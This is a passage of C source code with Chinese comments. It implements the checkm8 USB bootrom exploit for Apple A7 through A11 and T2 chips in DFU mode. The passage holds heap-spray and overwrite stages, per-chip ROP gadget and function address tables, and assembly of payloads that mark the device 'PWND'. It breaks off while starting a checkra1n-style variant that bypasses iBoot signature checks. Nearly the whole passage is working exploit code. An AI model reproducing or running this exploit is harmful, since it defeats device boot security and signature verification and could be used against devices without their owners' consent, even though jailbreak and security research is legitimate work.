            printf("  [对照] 跳过 overwrite\n");
        } else if (getenv("A7_SKIP_OW2")) {
            printf("  [跳过 overwrite] gaster 流程里没有带数据的 02/03\n");
        } else if (getenv("A7_ASYNC_OW")) {
            /* 只发 SETUP+DATA、不收状态阶段：设备不会 STALL，也就不会把 EP0 关死 */
            g_asyncDataLen = 0x30;
            cc = async_ctrl(0x02, 3, 0, 0x80, 0x30, ow, 1500, &sent);
            g_asyncDataLen = 0;
            printf("  overwrite(async) cc=%lu sent=0x%lX\n", cc, sent);
        } else {
            for (i = 0; i < 2; i++) {
                cc = 0;
                do_ctrl_out(0x02, 3, 0, 0x80, 0x30, ow, &cc);
                printf("  overwrite #%d cc=%lu %s\n", i + 1, cc,
                       cc == 6 ? "(STALL，最理想)" : (cc == 1 ? "(成功)" : (cc == 4 ? "(Transaction Error)" : "")));
                if (cc == 6 || cc == 1) break;
                Sleep(150);
            }
        }
        if (!getenv("A7_SKIP_OW") && !getenv("A7_ASYNC_OW") && cc != 6 && cc != 1 && cc != 4) {
            printf("  overwrite 彻底没反应，停\n");
            return 5;
        }

        /* 分诊：overwrite 之后到底是"设备不理人"还是"我们主机端点坏了"。
           注意：这段里的 ClearFeature 会把主机 EP0 的 TD 挂死，进而毁掉整轮，
           参考实现没有这一步。默认关闭，只在 A7_DIAG=1 时用于调试。 */
        if (!getenv("A7_SKIP_OW") && getenv("A7_DIAG")) {
            unsigned long d2[2] = {0, 0};
            unsigned long cf1 = 0, cf2 = 0;
            ioctl(IMAG_XHCI_NOOP, NULL, 0, d2, sizeof(d2), NULL);
            printf("  主机 noop cc=%lu\n", d2[0]);

            /* 主动清 EP0 的 halt：USB 规范说 STALL 之后下一个 SETUP 会自动清，
               但这颗 bootrom 显然没照做。ClearFeature(HALT) 是标准请求，
               由 USB 核处理，不经过 DFU 状态机，理论上能救。 */
            do_ctrl_out(0x02, 1, 0, 0x80, 0, NULL, &cf1);
            do_ctrl_out(0x02, 1, 0, 0x00, 0, NULL, &cf2);
            printf("  ClearFeature(EP80)=%lu (EP00)=%lu\n", cf1, cf2);
            {
                unsigned char pb[8];
                unsigned long pc2 = 0;
                ZeroMemory(pb, sizeof(pb));
                do_ctrl(0xA1, 3, 0, 0, 6, pb, &pc2);
                printf("  状态探针 cc=%lu state=%d\n", pc2, (int)pb[4]);
            }
            /* 端点还认不认 02/03？这是喷的时候唯一还有反应的请求 */
            {
                unsigned long pc4 = 0;
                do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &pc4);
                printf("  02/03 探针 cc=%lu\n", pc4);
            }
            {
                unsigned char dd[18];
                unsigned long pc3 = 0;
                ZeroMemory(dd, sizeof(dd));
                do_ctrl(0x80, 6, 0x0100, 0, 18, dd, &pc3);
                printf("  标准 GET_DESCRIPTOR cc=%lu  %02X%02X\n", pc3, dd[0], dd[1]);
                /* 只有彻底没救时才复位（会冲掉漏洞效果） */
                if (pc3 != 1 && cc == 6) {
                    printf("  端口复位救 EP0（会丢失效果，仅用于继续调试）...\n");
                    tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
                    Sleep(400);
                    printf("  复位后状态=%d\n", a7_dfu_state());
                }
            }
        }

        /* patch 数据：超时提到 5 秒 —— 万一设备是在"跳转途中"，需要时间缓过来 */
        g_ctrl_to = 5000;
        if (getenv("A7_ASYNC_PATCH")) {
            /* 只发 SETUP+DATA、不发状态阶段：被 halt 的是 EP0-IN（状态阶段是 IN），
               数据阶段是 OUT，理论上能进去。 */
            for (i = 0; i < off; i += 0x800) {
                int n = off - i;
                if (n > 0x800) n = 0x800;
                g_asyncDataLen = (unsigned long)n;
                cc = async_ctrl(0x21, 1, 0, 0, n, data + i, 2500, &sent);
                g_asyncDataLen = 0;
                printf("  dnload(async) %d/%d cc=%lu sent=0x%lX\n", i + n, off, cc, sent);
            }
        } else
        for (i = 0; i < off; i += 0x800) {
            int n = off - i;
            if (n > 0x800) n = 0x800;
            /* 参考抓包：wValue/wIndex 都是 0，中间不插 GETSTATUS */
            do_ctrl_out(0x21, 1, 0, 0, n, data + i, &cc);
            printf("  dnload %d/%d cc=%lu\n", i + n, off, cc);
            if (cc != 1) return 6;
        }
        do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);     /* 零长度收尾 */
        printf("  manifest 状态: %d %d %d\n", a7_dfu_state(), a7_dfu_state(), a7_dfu_state());
    }

    /* ---------------- 验收 ---------------- */
    /* gaster 在这一步提示"拔插两次"：设备要靠重新枚举才会以 pwned 身份回来。
       用主板蜂鸣器提醒，然后等用户操作。 */
    a7_beep(2);
    printf("  >>> 请现在拔插设备两次（听到蜂鸣）\n");
    Sleep(9000);
    a7_beep(1);
    Sleep(300);
    tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    printf("  之后串号: %s\n", ser[0] ? ser : "(读不到)");
    if (strstr(ser, "PWND:[")) { printf("  OK: pwned\n"); return 0; }
    printf("  未 pwned\n");
    return 7;
}

/* ================= A9 (S5L8000 / S5L8003)：iPhone 6s / 6s Plus / SE =================
   照 0x7ff/gaster（Apache-2.0）的 checkm8_stage_{reset,setup,spray,patch} 写：
       RESET -> SETUP -> SPRAY -> PATCH
   与 A7 的差别：
     · spray 不是 7936 次 02/03，而是 [stall(02/03 wLen=0) 必须 STALL +
       async leak(0x40) + async no_leak(0xC1)] 三连循环（后两者 1ms 取消、0 字节），
       成功后 DFU_CLR_STATUS wLength=0xC1
     · setup 的溢出边界 0x500（gaster 8000/8003 的 config_overwrite_pad）
     · overwrite 0x30 字节，callback(+0x20)=insecure_memory_base=0x180380000
     · payload A9 版：280B = 176 代码 + 104 A9 结构体；
       handler 248B = 192 代码 + 56 handle 结构体
   常量（iBoot-2234.0.0.2.22 / 2234.0.0.3.3 相同）：
     patch 0x10000812C, ttbr0 0x1800C8000(vrom +0x400), memcpy 0x100011030,
     boot_tramp_end 0x1800E1000, gUSBSerialNumber 0x180087958,
     dfu_handle_request 0x1800878F8, dfu_handle_bus_reset 0x180087928,
     usb_core_do_transfer 0x10000EE78, handle_interface_request 0x10000F1B0,
     usb_create_string_descriptor 0x10000E354, serial_string 0x1800807DA */

/* ================= A8 / A9 / A10 / A11：gaster checkm8（官方开源流程） =================
   照 0x7ff/gaster（Apache-2.0）的 checkm8_check_usb_device + stage_{reset,setup,spray,patch}：
       RESET -> SETUP -> SPRAY -> PATCH
   kind 0  A9（0x8000/0x8003）：payload_A9（280B = 176 代码 + 104 结构体）
   kind 1  A8（0x7000/0x7001）：payload_notA9（216B = 120 代码 + 96 结构体）
   kind 2  A10/A10X/A11/T2（0x8010/0x8011/0x8015/0x8012/0x8001）：
           data 前 0x610 字节是 ttbr0 ROP 回调表（vrom 0x400、sram 0x600），
           patch_addr 要 +0x2000000，overwrite 前先 stall+leak，
           overwrite 本身也要两个指针：callback=nop_gadget, next=insecure_memory_base
   要点：
     · 结构体里 pwnd[2] 起的字段同时充当 payload 的常量池（偏移必须严格对齐）
     · 02/03 (SET_FEATURE HALT) 带 0x30 overwrite，期望 STALL
     · RESET 阶段要求 GET_STATUS 依次回 state 6 -> 7 -> 8 */

typedef struct { unsigned long long func, arg; } a_cbs_t;

typedef struct {
    const char *name;
    const char *cpid;           /* 串号里匹配的 CPID */
    int kind;                   /* 0=A9, 1=A8(notA9), 2=A10/A11(ttbr0) */
    unsigned int pad;           /* config_overwrite_pad（0x500/0x540/0x5C0） */
    int hole;                   /* config_hole（kind 2 用） */
    unsigned long long patch_addr, memcpy_addr, boot_tramp_end, gUSBSerialNumber,
        dfu_handle_request, dfu_handle_bus_reset, usb_core_do_transfer,
        handle_interface_request, insecure_memory_base,
        usb_create_string_descriptor, usb_serial_number_string_descriptor,
        ttbr0_addr, ttbr0_vrom_off, ttbr0_sram_off,
        write_ttbr0, tlbi, func_gadget, ret_gadget, nop_gadget;
} a_chip_t;

static const a_chip_t g_chips[] = {
    { "A8", "CPID:7000", 1, 0x500, 0,
      0x100007E98ULL, 0x100010E70ULL, 0x1800E1000ULL, 0x1800888C8ULL,
      0x180088878ULL, 0x180088898ULL, 0x10000EBB4ULL,
      0x10000EEE4ULL, 0x180380000ULL,
      0x10000E074ULL, 0x18008062AULL,
      0, 0, 0, 0, 0, 0, 0, 0 },
    { "A8", "CPID:7001", 1, 0x500, 0,
      0x10000AD04ULL, 0x100013F10ULL, 0x1800E1000ULL, 0x180088E48ULL,
      0x180088DF8ULL, 0x180088E18ULL, 0x100011BB4ULL,
      0x100011EE4ULL, 0x180380000ULL,
      0x100011074ULL, 0x180080C2AULL,
      0, 0, 0, 0, 0, 0, 0, 0 },
    { "A9", "CPID:8003", 0, 0x500, 0,
      0x10000812CULL, 0x100011030ULL, 0x1800E1000ULL, 0x180087958ULL,
      0x1800878F8ULL, 0x180087928ULL, 0x10000EE78ULL,
      0x10000F1B0ULL, 0x180380000ULL,
      0x10000E354ULL, 0x1800807DAULL,
      0x1800C8000ULL, 0x400, 0, 0, 0, 0, 0, 0 },
    { "A9", "CPID:8000", 0, 0x500, 0,
      0x10000812CULL, 0x100011030ULL, 0x1800E1000ULL, 0x180087958ULL,
      0x1800878F8ULL, 0x180087928ULL, 0x10000EE78ULL,
      0x10000F1B0ULL, 0x180380000ULL,
      0x10000E354ULL, 0x1800807DAULL,
      0x1800C8000ULL, 0x400, 0, 0, 0, 0, 0, 0 },
    { "A10", "CPID:8010", 2, 0x5C0, 5,
      0x1000074ACULL, 0x100010730ULL, 0x1800B0000ULL, 0x180083CF8ULL,
      0x180088B48ULL, 0x180088B78ULL, 0x10000DC98ULL,
      0x10000DFB8ULL, 0x1800B0000ULL,
      0x10000D150ULL, 0x1800805DAULL,
      0x1800A0000ULL, 0x400, 0x600,
      0x1000003E4ULL, 0x100000434ULL, 0x10000CC4CULL, 0x10000015CULL, 0x10000CC6CULL },
    { "A10X", "CPID:8011", 2, 0x540, 6,
      0x100007630ULL, 0x100010950ULL, 0x1800B0000ULL, 0x180083D28ULL,
      0x180088A58ULL, 0x180088A88ULL, 0x10000DD64ULL,
      0x10000E08CULL, 0x1800B0000ULL,
      0x10000D234ULL, 0x18008062AULL,
      0x1800A0000ULL, 0x400, 0x600,
      0x1000003F4ULL, 0x100000444ULL, 0x10000CCECULL, 0x100000148ULL, 0x10000CD0CULL },
    { "A11", "CPID:8015", 2, 0x540, 6,
      0x10000624CULL, 0x10000E9D0ULL, 0x18001C000ULL, 0x180003A78ULL,
      0x180008638ULL, 0x180008668ULL, 0x10000B9A8ULL,
      0x10000BCCCULL, 0x18001C000ULL,
      0x10000AE80ULL, 0x1800008FAULL,
      0x18000C000ULL, 0x400, 0x600,
      0x10000045CULL, 0x1000004ACULL, 0x10000A9ACULL, 0x100000148ULL, 0x10000A9C4ULL },
    { "T2", "CPID:8012", 2, 0x540, 6,
      0x100004854ULL, 0x10000EA30ULL, 0x18001C000ULL, 0x180003AF8ULL,
      0x180008B08ULL, 0x180008B38ULL, 0x10000BD20ULL,
      0x10000BFFCULL, 0x18001C000ULL,
      0x10000B1CCULL, 0x18000082AULL,
      0x18000C000ULL, 0x400, 0x600,
      0x100000444ULL, 0x100000494ULL, 0x100008DA0ULL, 0x10000012CULL, 0x100008DB8ULL },
    { "8001", "CPID:8001", 2, 0x5C0, 6,
      0x100007668ULL, 0x1000106F0ULL, 0x180044000ULL, 0x180047578ULL,
      0x18004C378ULL, 0x18004C3A8ULL, 0x10000DDA4ULL,
      0x10000E0B4ULL, 0x180000000ULL,
      0x10000D280ULL, 0x18004486AULL,
      0x180050000ULL, 0x400, 0x600,
      0x1000003B4ULL, 0x100000404ULL, 0x10000CD40ULL, 0x100000118ULL, 0x10000CD60ULL },
};

static unsigned char g_a9_iser = 4;

static void a9_put64(unsigned char *p, unsigned long long v) { memcpy(p, &v, 8); }

/* GET_STATUS：成功返回 1 并输出 6 字节（[0]=status, [4]=state） */
static int a9_status(unsigned char *st6)
{
    unsigned long cc = 0;
    ZeroMemory(st6, 6);
    do_ctrl(0xA1, 3, 0, 0, 6, st6, &cc);
    return (cc == 1 || cc == 13);
}

static int a9_stage_reset(void)
{
    static unsigned char z[0x40];
    unsigned char st[6];
    unsigned long cc = 0;
    memset(z, 0, sizeof(z));
    do_ctrl_out(0x21, 1, 0, 0, 16, z, &cc);
    printf("   [RESET] dnload16 cc=%lu\n", cc);
    if (!(cc == 1 || cc == 13)) return 0;
    do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
    printf("   [RESET] dnload0 cc=%lu\n", cc);
    if (!(cc == 1 || cc == 13)) return 0;
    a9_status(st);
    printf("   [RESET] st1=%u\n", st[4]);
    if (st[0] != 0 || st[4] != 6) return 0;
    a9_status(st);
    printf("   [RESET] st2=%u\n", st[4]);
    if (st[0] != 0 || st[4] != 7) return 0;
    a9_status(st);
    printf("   [RESET] st3=%u\n", st[4]);
    if (st[0] != 0 || st[4] != 8) return 0;
    do_ctrl_out(0x21, 1, 0, 0, 0x40, z, &cc);
    printf("   [RESET] dnload64 cc=%lu\n", cc);
    return (cc == 1 || cc == 13);
}

static int a9_stage_setup(unsigned pad)
{
    static unsigned char zeros[0x800];
    static const unsigned long rot[6] = { 4000, 5000, 0, 1000, 2000, 3000 }; /* gaster: 4,5,0,1,2,3 ms 轮转 */
    unsigned long cc = 0, sent = 0;
    unsigned long d0 = 0, d1 = 0, dstep = 0;
    int loops = 1, sweep = 0, nstep = 6, i, i_max;
    const char *sw = getenv("A9_SETUP_SWEEP");   /* "from:to:step[:loops]" 单位 µs */

    memset(zeros, 0, sizeof(zeros));
    if (sw && sscanf(sw, "%lu:%lu:%lu:%d", &d0, &d1, &dstep, &loops) >= 3 && dstep > 0 && d1 >= d0) {
        sweep = 1;
        nstep = (int)((d1 - d0) / dstep) + 1;
        i_max = nstep * (loops > 0 ? loops : 1);
    } else {
        i_max = 30;   /* gaster 无限重试，这里 30 次（5 轮） */
    }
    {
        int pass;
        for (pass = 0; pass < 2; pass++) {
            if (pass == 1) {
                /* gaster 的毫秒轮转在 xHCI 上命中不了窗口（实测 0ms→0、1ms→0x700+）：
                   自动改用 µs 级扫描做兜底（用户自己给了 A9_SETUP_SWEEP 就只按它跑）。 */
                if (sweep) break;
                sweep = 1; d0 = 100; d1 = 1300; dstep = 50; loops = 1;
                nstep = (int)((d1 - d0) / dstep) + 1;
                i_max = nstep;
            }
            printf("   [SETUP] pad=0x%lX %s\n", pad, sweep && pass == 0 ? "sweep" : (pass == 1 ? "us-sweep(fallback)" : "gaster-rot"));
            for (i = 0; i < i_max; i++) {
                unsigned long delay_us = sweep ? (d0 + (unsigned long)(i % nstep) * dstep) : rot[i % nstep];
                g_asyncDataLen = 0x800;
                cc = async_ctrl(0x21, 1, 0, 0, 0x800, zeros, delay_us, &sent);
                g_asyncDataLen = 0;
                printf("   [SETUP] #%d delay=%luus sent=0x%lX cc=%lu\n", i + 1, delay_us, sent, cc);
                if (sent < pad) {
                    unsigned long c2 = 0;
                    do_ctrl_out(0x00, 0, 0, 0, (int)(pad - sent), zeros, &c2);
                    printf("   [SETUP] push %lu cc=%lu%s\n", (unsigned long)(pad - sent), c2,
                           c2 == 6 ? " (STALL OK)" : "");
                    if (c2 == 6) return 1;
                }
                do_ctrl_out(0x21, 1, 0, 0, 0x40, zeros, &cc);
            }
        }
    }
    return 0;
}

/* kind 0/1：stall+leak+no_leak 三连；kind 2：async stall(0xC0)+leak + hole×no_leak + leak/no_leak */
static int a9_stage_spray(const a_chip_t *c)
{
    static unsigned char zc1[0xC1];
    unsigned long cc = 0, sent = 0;
    int val = (3 << 8) | g_a9_iser;
    int rounds = 0, i;
    memset(zc1, 0, sizeof(zc1));

    if (c->kind <= 1) {
        for (;;) {
            int ok = 1;
            do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
            if (cc != 6) ok = 0;
            if (ok) {
                cc = async_ctrl(0x80, 6, val, 10, 0x40, NULL, 1000, &sent);
                if (sent != 0) ok = 0;
            }
            if (ok) {
                cc = async_ctrl(0x80, 6, val, 10, 0xC1, NULL, 1000, &sent);
                if (sent != 0) ok = 0;
            }
            rounds++;
            if (ok) break;
            if (rounds >= 200000) { printf("   [SPRAY] 循环 %d 轮未成功\n", rounds); return 0; }
            if ((rounds % 2000) == 0) printf("   [SPRAY] rounds=%d\n", rounds);
        }
        printf("   [SPRAY] ok, rounds=%d\n", rounds);
    } else {
        /* checkm8_stall：async GET_DESCRIPTOR(0xC0) 截断 + leak(0x40) */
        unsigned long tmo_ms = 4;
        for (;;) {
            cc = async_ctrl(0x80, 6, val, 10, 0xC0, NULL, tmo_ms * 1000, &sent);
            if (sent < 0xC0) {
                cc = async_ctrl(0x80, 6, val, 10, 0x40, NULL, 1000, &sent);
                if (sent == 0) break;
            }
            tmo_ms = (tmo_ms + 1) % 6;
            if (++rounds >= 20000) { printf("   [SPRAY] stall 循环 %d 轮未成功\n", rounds); return 0; }
        }
        printf("   [SPRAY] stall ok (%d 轮)\n", rounds + 1);
        for (i = 0; i < c->hole; i++) {
            int g2 = 0;
            for (;;) {
                cc = async_ctrl(0x80, 6, val, 10, 0xC1, NULL, 1000, &sent);
                if (sent == 0) break;
                if (++g2 > 5000) { printf("   [SPRAY] hole no_leak #%d 失败\n", i); return 0; }
            }
        }
        printf("   [SPRAY] hole=%d no_leak ok\n", c->hole);
        for (;;) {
            cc = async_ctrl(0x80, 6, val, 10, 0x40, NULL, 1000, &sent);
            if (sent != 0) continue;
            cc = async_ctrl(0x80, 6, val, 10, 0xC1, NULL, 1000, &sent);
            if (sent != 0) continue;
            break;
        }
        printf("   [SPRAY] leak/no_leak ok\n");
    }
    do_ctrl_out(0x21, 4, 0, 0, 0xC1, zc1, &cc);
    printf("   [SPRAY] clr_status cc=%lu\n", cc);
    return 1;
}

/* gaster 的 usb_rop_callbacks 原样移植（A10/A11 的 ttbr0 ROP 回调表） */
#define A9_MAX_BLOCK 0x50
static size_t a_usb_rop_callbacks(unsigned char *buf, unsigned long long addr,
                                  const a_cbs_t *cbs, size_t cnt, unsigned long long func_gadget)
{
    unsigned char b0[A9_MAX_BLOCK], b1[A9_MAX_BLOCK];
    size_t i, j, sz = 0, n0, n1;
    unsigned long long reg;
    for (i = 0; i < cnt; i += 5) {
        n1 = n0 = 0;
        for (j = 0; j < 5; j++) {
            addr += A9_MAX_BLOCK / 5;
            if (j == 4) addr += A9_MAX_BLOCK;
            if (i + j < cnt - 1) {
                reg = func_gadget; memcpy(b0 + n0, &reg, 8); n0 += 8;
                reg = addr;        memcpy(b0 + n0, &reg, 8); n0 += 8;
                reg = cbs[i + j].arg;  memcpy(b1 + n1, &reg, 8); n1 += 8;
                reg = cbs[i + j].func; memcpy(b1 + n1, &reg, 8); n1 += 8;
            } else if (i + j == cnt - 1) {
                reg = func_gadget; memcpy(b0 + n0, &reg, 8); n0 += 8;
                reg = 0;           memcpy(b0 + n0, &reg, 8); n0 += 8;
                reg = cbs[i + j].arg;  memcpy(b1 + n1, &reg, 8); n1 += 8;
                reg = cbs[i + j].func; memcpy(b1 + n1, &reg, 8); n1 += 8;
            } else {
                reg = 0; memcpy(b0 + n0, &reg, 8); n0 += 8;
                reg = 0; memcpy(b0 + n0, &reg, 8); n0 += 8;
            }
        }
        memcpy(buf + sz, b0, n0); sz += n0;
        memcpy(buf + sz, b1, n1); sz += n1;
    }
    return sz;
}

static int a9_stage_patch(const a_chip_t *c, unsigned long port)
{
    static unsigned char data[0x1000];
    static unsigned char ow[0x30];
    static unsigned char z16[16];
    unsigned char st[6];
    char ser[256];
    unsigned long cc = 0;
    unsigned long die[2];
    int off = 0, i;
    unsigned long long notA9_patch = c->patch_addr;

    memset(data, 0, sizeof(data));

    if (c->kind == 2) {
        a_cbs_t cbs[6];
        a9_put64(data + c->ttbr0_vrom_off,     0x1000006A5ULL);
        a9_put64(data + c->ttbr0_vrom_off + 8, 0x60000100000625ULL);
        a9_put64(data + c->ttbr0_sram_off,     0x60000180000625ULL);
        a9_put64(data + c->ttbr0_sram_off + 8, 0x1800006A5ULL);
        cbs[0].func = c->write_ttbr0; cbs[0].arg = c->insecure_memory_base;
        cbs[1].func = c->tlbi;        cbs[1].arg = 0;
        cbs[2].func = c->insecure_memory_base + 0x2000000ULL + c->ttbr0_sram_off + 16; cbs[2].arg = 0;
        cbs[3].func = c->write_ttbr0; cbs[3].arg = c->ttbr0_addr;
        cbs[4].func = c->tlbi;        cbs[4].arg = 0;
        cbs[5].func = c->ret_gadget;  cbs[5].arg = 0;
        a_usb_rop_callbacks(data + 0x20, c->insecure_memory_base, cbs, 6, c->func_gadget);
        off = (int)c->ttbr0_sram_off + 16;      /* 0x610 */
        notA9_patch += 0x2000000ULL;
    }

    if (c->kind == 0) {
        memcpy(data + off, g_a9_payload_A9, 176); off += 176;   /* payload_A9.bin 280 = 176 代码 + 104 结构体 */
        {
            unsigned char *p = data + off;
            memcpy(p, " PWND:[checkm8]", 16);
            a9_put64(p + 16, c->boot_tramp_end - 192 - 56);   /* payload_dest */
            a9_put64(p + 24, c->dfu_handle_bus_reset);
            a9_put64(p + 32, c->dfu_handle_request);
            a9_put64(p + 40, 176 + 104);                      /* payload_off */
            a9_put64(p + 48, 192 + 56);                       /* payload_sz */
            a9_put64(p + 56, c->memcpy_addr);
            a9_put64(p + 64, c->gUSBSerialNumber);
            a9_put64(p + 72, c->usb_create_string_descriptor);
            a9_put64(p + 80, c->usb_serial_number_string_descriptor);
            a9_put64(p + 88, c->ttbr0_addr + c->ttbr0_vrom_off);
            a9_put64(p + 96, c->patch_addr);
            off += 104;
        }
    } else {
        memcpy(data + off, g_a7_payload_notA9, 120); off += 120; /* payload_notA9.bin 216 = 120 代码 + 96 结构体 */
        {
            unsigned char *p = data + off;
            memcpy(p, " PWND:[checkm8]", 16);
            a9_put64(p + 16, c->boot_tramp_end - 192 - 56);
            a9_put64(p + 24, c->dfu_handle_bus_reset);
            a9_put64(p + 32, c->dfu_handle_request);
            a9_put64(p + 40, 120 + 96);
            a9_put64(p + 48, 192 + 56);
            a9_put64(p + 56, c->memcpy_addr);
            a9_put64(p + 64, c->gUSBSerialNumber);
            a9_put64(p + 72, c->usb_create_string_descriptor);
            a9_put64(p + 80, c->usb_serial_number_string_descriptor);
            a9_put64(p + 88, notA9_patch);
            off += 96;
        }
    }
    memcpy(data + off, g_a7_handler, 192); off += 192;          /* handler 248 = 192 代码 + 56 结构体 */
    {
        unsigned char *p = data + off;
        a9_put64(p + 0,  c->handle_interface_request);
        a9_put64(p + 8,  c->insecure_memory_base);
        a9_put64(p + 16, 0x6578656365786563ULL);   /* EXEC */
        a9_put64(p + 24, 0x646F6E65646F6E65ULL);   /* DONE */
        a9_put64(p + 32, 0x6D656D636D656D63ULL);   /* MEMC */
        a9_put64(p + 40, c->memcpy_addr);
        a9_put64(p + 48, c->usb_core_do_transfer);
        off += 56;
    }
    printf("   [PATCH] %s data=%d bytes\n", c->name, off);

    if (c->kind == 2) {
        unsigned long cc2 = 0, sent2 = 0;
        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc2);
        if (cc2 != 6) { printf("   [PATCH] pre-stall cc=%lu 失败\n", cc2); return 0; }
        cc2 = async_ctrl(0x80, 6, (3 << 8) | g_a9_iser, 10, 0x40, NULL, 1000, &sent2);
        if (sent2 != 0) { printf("   [PATCH] pre-leak sent=%lu 失败\n", sent2); return 0; }
    }

    memset(ow, 0, sizeof(ow));
    if (c->kind == 2) {
        a9_put64(ow + 0x20, c->nop_gadget);
        a9_put64(ow + 0x28, c->insecure_memory_base);
    } else {
        a9_put64(ow + 0x20, c->insecure_memory_base);
    }
    do_ctrl_out(0x02, 3, 0, 0x80, 0x30, ow, &cc);
    printf("   [PATCH] overwrite cc=%lu%s\n", cc, cc == 6 ? " (STALL OK)" : "");
    if (!(cc == 6 || cc == 1 || cc == 4)) return 0;

    for (i = 0; i < off; i += 0x800) {
        int n = off - i;
        if (n > 0x800) n = 0x800;
        do_ctrl_out(0x21, 1, 0, 0, n, data + i, &cc);
        printf("   [PATCH] dnload %d/%d cc=%lu\n", i + n, off, cc);
    }
    do_ctrl_out(0x21, 1, 0, 0, 16, z16, &cc);
    do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
    for (i = 0; i < 3; i++) {
        a9_status(st);
        printf("   [PATCH] status state=%u\n", st[4]);
    }

    die[0] = port; die[1] = 0x103;
    Sleep(600);
    for (i = 0; i < 12; i++) {
        tlog_mark("a-wait");
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
        Sleep(300);
        ZeroMemory(ser, sizeof(ser));
        read_serial(ser, sizeof(ser));
        printf("   [PATCH] after[%d]: %s\n", i + 1, ser[0] ? ser : "(读不到)");
        if (strstr(ser, "PWND:[")) return 1;
        Sleep(500);
    }
    return 0;
}

static int a_pwn_chip(unsigned long port, const a_chip_t *c)
{
    unsigned long die[2];
    unsigned long cc = 0;
    unsigned char dd[18];
    char ser[256];

    die[0] = port; die[1] = 0x103;
    printf("[%s] %s (kind=%d pad=0x%X hole=%d)\n", c->name, c->cpid, c->kind, c->pad, c->hole);
    tlog_mark("apwn");
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    printf("  dev: %s\n", ser[0] ? ser : "(读不到)");
    if (!strstr(ser, c->cpid)) { printf("  串号不是 %s，停手\n", c->cpid); return 1; }
    if (strstr(ser, "PWND:[")) { printf("  已经是 pwned DFU\n"); return 0; }

    ZeroMemory(dd, sizeof(dd));
    do_ctrl(0x80, 6, 0x0100, 0, 18, dd, &cc);
    g_a9_iser = (dd[16] != 0) ? dd[16] : 4;
    printf("  iSerialNumber=%u\n", g_a9_iser);

    printf("[1/4] RESET\n");
    if (!a9_stage_reset()) { printf("  RESET 失败\n"); return 2; }
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);
    printf("[2/4] SETUP\n");
    if (!a9_stage_setup(c->pad)) { printf("  SETUP 失败\n"); return 3; }
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);
    printf("[3/4] SPRAY\n");
    if (!a9_stage_spray(c)) { printf("  SPRAY 失败\n"); return 4; }
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);
    printf("[4/4] PATCH\n");
    if (!a9_stage_patch(c, port)) { printf("  未 PWND\n"); return 7; }
    printf("  OK: PWND\n");
    return 0;
}

static const a_chip_t *a_find_chip(const char *ser)
{
    int i, n = (int)(sizeof(g_chips) / sizeof(g_chips[0]));
    for (i = 0; i < n; i++)
        if (strstr(ser, g_chips[i].cpid)) return &g_chips[i];
    return NULL;
}

/* 命令入口：a8/a9/a10/a11/apwn 都走这里，按串号 CPID 自动选配置 */
static int apwn(unsigned long port)
{
    unsigned long die[2];
    char ser[256];
    const a_chip_t *c;

    die[0] = port; die[1] = 0x103;
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    if (!ser[0]) { printf("[apwn] 读不到设备串号\n"); return 1; }
    c = a_find_chip(ser);
    printf("[apwn] %s\n", ser);
    if (!c) {
        printf("[apwn] 不认识的 CPID。支持: A8(7000/7001) A9(8000/8003) A10(8010) A10X(8011) A11(8015) T2(8012)\n");
        return 1;
    }
    return a_pwn_chip(port, c);
}

/* ================= checkra1n / ra1npoc 风格 A10（YOLO:checkra1n） =================
   照 kok3shidoll/ra1npoc（MIT，checkra1n 0.1337 派生）exploit/new.c 移植：
     [SETUP]  初始 0x800 普通 DNLOAD → 循环「async 0x21/1 0x800 取消 + 0x00/0 顶
              (push - sent) 字节」，设备 STALL 即命中 → leak 循环（async 0x80/6
              wValue=0x0304 wIndex=0x040a 0xC0 取消 + 同步 0x40 期望 1ms 超时）
              → USBReqStall × loop → CLRSTATUS(0x21/4 wLen 0xC1)
     [重枚举]  PORT 复位寻址
     [TRIGGER] 2× stall → 0x00/0 0x30 覆盖（dfu_callback.next = payload.next）
              → 0x800 分包 DNLOAD「0x600 JOP 回调链 + yolo shellcode」→ 0x21/4 abort
   与 gaster（apwn）的区别是末尾 payload 换成 checkra1n 的 yolo shellcode：
   bootrom 内存里挂钩后，随后加载的 iBSS/iBoot 验签被绕掉，设备以
   YOLO:checkra1n 串号回归 DFU（= turdusra1n -D，turdus_merula -o 的前置条件）。
   可调环境变量：A13_SETUP_US="from:to:step"、A13_PUSH、A13_LEAK_US。 */

typedef struct {
    const char *name;
    const char *cpid;
    unsigned int push;                  /* setup 的溢出边界（ra1npoc 的 push） */
    unsigned int loop;                  /* setup 尾部 USBReqStall 次数 */
    unsigned long long base_address;    /* SRAM 链基址 / payload.next */
    unsigned long long func_gadget;     /* JOP 派发 gadget */
    unsigned long long write_prim2;     /* 写 32bit + 参数 的原语 */
    unsigned long long dcache_line;     /* arm_clean_invalidate_dcache_line */
    unsigned long long icache;          /* arm_invalidate_icache */
    unsigned long long enter_cs, exit_cs;
    unsigned long long write_ttbr0, tlbi;
    unsigned long long ttbr0_patch_base, ttbr0_base, bootstrap_task_lr;
    unsigned long long next;            /* trigger 覆盖的 dfu_callback.next = payload.next */
    unsigned int payload_start_offset;
    const unsigned char *shellcode;
    unsigned int shellcode_len;
} a13_chip_t;

static const a13_chip_t g_a13_chips[] = {
    /* A10 (T8010)：ra1npoc generateStage1(0x8010) / setupStage(0x8010) 原值 */
